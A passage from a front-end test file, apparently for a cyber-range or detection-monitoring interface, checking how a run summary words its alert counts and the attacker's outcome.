    expect(container.querySelector(".lv--watch")).not.toBeNull();
    expect(text(container, ".lv-ar-open-head b")).toBe("Action 4");
    unmount();
  });
});

describe("the Runs list's words for a run nobody scripted", () => {
  it("counts over the actions that reached the range, with those that reached nothing apart, and never what took effect", () => {
    const value = standIn();
    const summary = { score: value.score, kind: value.kind, running: false };
    expect(recordedScoreWords(summary)).toBe("Alerted on 0 of 4 actions that reached the range, 4 seen, 0 unseen (1 reached nothing)");
    expect(recordedOutcomeWords(summary)).toBe("The attacker reached its goal, 00:42.0 into the run. No action was stopped.");
  });
});
